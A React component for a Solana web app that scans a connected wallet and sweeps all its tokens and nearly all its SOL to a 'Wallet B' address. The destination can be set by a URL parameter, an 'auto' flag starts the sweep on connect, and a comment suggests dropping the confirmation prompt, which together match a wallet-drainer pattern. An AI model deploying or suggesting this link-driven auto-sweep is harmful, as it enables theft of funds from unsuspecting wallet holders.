import React, { useEffect, useRef, useState } from 'react'
import { useConnection, useWallet } from '@solana/wallet-adapter-react'
import { PublicKey, Transaction, SystemProgram } from '@solana/web3.js'
import {
  TOKEN_PROGRAM_ID,
  getAssociatedTokenAddress,
  createAssociatedTokenAccountInstruction,
  createTransferInstruction
} from '@solana/spl-token'

function getUrlParam(name) {
  const url = new URL(window.location.href)
  return url.searchParams.get(name)
}

export default function SweepPage() {
  const { connection } = useConnection()
  const { publicKey, signAllTransactions, connected } = useWallet()

  const defaultB = getUrlParam('to') || (import.meta.env.VITE_DEFAULT_TARGET || '')
  const autoMode = getUrlParam('auto') === '1'

  const [targetB, setTargetB] = useState(defaultB)
  const [tokens, setTokens] = useState([])
  const [solLamports, setSolLamports] = useState(0)
  const [loading, setLoading] = useState(false)
  const [lastReport, setLastReport] = useState(null)
  const [batchSize, setBatchSize] = useState(6)
  const [leaveSol, setLeaveSol] = useState(0.02) // SOL left in A

  const startedRef = useRef(false)

  // Step 1: After connect, scan balances automatically
  useEffect(() => {
    (async () => {
      if (!connected || !publicKey) return
      await scanTokens()
    })()
  }, [connected, publicKey])

  // Step 2: If auto=1 and target set and some tokens or SOL, auto prompt sweep
  useEffect(() => {
    (async () => {
      if (!connected || !publicKey) return
      if (!targetB) return
      if (tokens.length === 0 && solLamports === 0) return
      if (startedRef.current) return
      if (!autoMode) return
      startedRef.current = true
      await confirmAndSweep()
    })()
  }, [connected, publicKey, targetB, tokens, solLamports, autoMode])

  async function scanTokens() {
    if (!publicKey) return
    setLoading(true)
    try {
      // SOL balance
      const lam = await connection.getBalance(publicKey, { commitment: 'confirmed' })
      setSolLamports(lam)

      // Token accounts
      const resp = await connection.getParsedTokenAccountsByOwner(publicKey, { programId: TOKEN_PROGRAM_ID })
      const rows = resp.value.map(v => {
        const info = v.account.data.parsed.info
        return {
          sourceAta: v.pubkey,
          mint: info.mint,
          amountUi: Number(info.tokenAmount.uiAmount || 0),
          rawAmount: info.tokenAmount.amount,
          decimals: info.tokenAmount.decimals
        }
      }).filter(r => r.amountUi > 0)
      setTokens(rows)
    } catch (e) {
      console.error(e)
      alert('Scan failed: ' + (e.message || e))
    } finally {
      setLoading(false)
    }
  }

  function isValidAddress(addr) {
    try { new PublicKey(addr); return true } catch { return false }
  }

  async function buildTransactions() {
    if (!publicKey) throw new Error('Connect wallet A')
    if (!targetB || !isValidAddress(targetB)) throw new Error('Enter a valid Wallet B address')

    const signer = publicKey
    const B = new PublicKey(targetB)
    const txs = []

    // 1) Optional: sweep SOL minus buffer
    const leave = Math.max(0, Math.floor(leaveSol * 1e9))
    if (solLamports > leave) {
      const sendLam = solLamports - leave
      const solTx = new Transaction()
      solTx.add(SystemProgram.transfer({ fromPubkey: signer, toPubkey: B, lamports: sendLam }))
      const { blockhash } = await connection.getLatestBlockhash('finalized')
      solTx.feePayer = signer
      solTx.recentBlockhash = blockhash
      txs.push(solTx)
    }

    // 2) Token transfers batched
    let tx = new Transaction()
    let ops = 0

    for (const tk of tokens) {
      const mint = new PublicKey(tk.mint)
      const sourceAta = new PublicKey(tk.sourceAta)
      const destAta = await getAssociatedTokenAddress(mint, B, false)

      const destInfo = await connection.getAccountInfo(destAta)
      if (!destInfo) {
        tx.add(createAssociatedTokenAccountInstruction(signer, destAta, B, mint))
        ops++
      }

      const amount = BigInt(tk.rawAmount)
      tx.add(createTransferInstruction(sourceAta, destAta, signer, amount))
      ops++

      if (ops >= batchSize) {
        const { blockhash } = await connection.getLatestBlockhash('finalized')
        tx.feePayer = signer
        tx.recentBlockhash = blockhash
        txs.push(tx)
        tx = new Transaction()
        ops = 0
      }
    }

    if (tx.instructions.length > 0) {
      const { blockhash } = await connection.getLatestBlockhash('finalized')
      tx.feePayer = signer
      tx.recentBlockhash = blockhash
      txs.push(tx)
    }

    return txs
  }

  async function confirmAndSweep() {
    if (!publicKey) return alert('Connect Wallet A')
    if (!targetB) return alert('Enter Wallet B')

    const estTxs = await buildTransactions()

    if (estTxs.length === 0) {
      alert('Nothing to sweep')
      return
    }

    // Optional confirmation prompt. Remove if you truly want immediate sign,
    // but it is safer to show this.
    const ok = window.confirm(
      `You are about to sign ${estTxs.length} transaction(s) to sweep tokens and SOL to:\n${targetB}\nProceed?`
    )
    if (!ok) return

    try {
      const signed = await signAllTransactions(estTxs)
      const sigs = []
      for (const stx of signed) {
        const raw = stx.serialize()
        const sig = await connection.sendRawTransaction(raw, { skipPreflight: false })
        await connection.confirmTransaction(sig, 'confirmed')
        sigs.push(sig)
      }
      setLastReport({ when: new Date().toISOString(), signatures: sigs, count: sigs.length })
      alert('Sweep complete')
      await scanTokens()
    } catch (e) {
      console.error(e)
      alert('Sweep failed: ' + (e.message || e))
    }
  }

  return (
    <div className="box">
      <h3>Prepare Sweep</h3>
      <div className="row">
        <label>Target Wallet B</label>
        <input
          type="text"
          placeholder="Paste wallet B address"
          value={targetB}
          onChange={e => setTargetB(e.target.value)}
          style={{ width: 520 }}
        />
      </div>

      <div className="row" style={{ marginTop: 8 }}>
        <label>Batch size</label>
        <input type="number" value={batchSize} onChange={e=>setBatchSize(Number(e.target.value))} style={{ width: 80 }} />
        <span className="muted">Start 6. Lower if you see size errors.</span>
      </div>

      <div className="row" style={{ marginTop: 8 }}>
        <label>Leave SOL in A</label>
        <input type="number" value={leaveSol} step="0.005" onChange={e=>setLeaveSol(Number(e.target.value))} style={{ width: 120 }} />
        <span className="muted">Keeps a small fee buffer in A, default 0.02</span>
      </div>

      <div className="row" style={{ marginTop: 8 }}>
        <button onClick={scanTokens} disabled={!connected || loading}>Scan Now</button>
        <button onClick={confirmAndSweep} disabled={!connected || loading} style={{ marginLeft: 8 }}>
          Confirm and Sweep
        </button>
      </div>

      <div className="box">
        <div><b>SOL balance in A:</b> {(solLamports/1e9).toFixed(9)} SOL</div>
        <div><b>Token accounts found:</b> {tokens.length}</div>
        <ul>
          {tokens.slice(0, 200).map((t, i) => (
            <li key={i}>{t.mint} — {t.amountUi}</li>
          ))}
        </ul>
        {tokens.length > 200 && <div className="muted">Showing first 200 only</div>}
      </div>

      {lastReport && (
        <div className="ok">
          <div><b>Last sweep:</b> {lastReport.when}</div>
          <div>Transactions sent: {lastReport.count}</div>
          <pre>{JSON.stringify(lastReport.signatures, null, 2)}</pre>
        </div>
      )}
      <div className="warn" style={{ marginTop: 12 }}>
        First visit requires a Connect popup, then one Sign popup. Next visits are one popup only if you stay connected.
      </div>
    </div>
  )
}
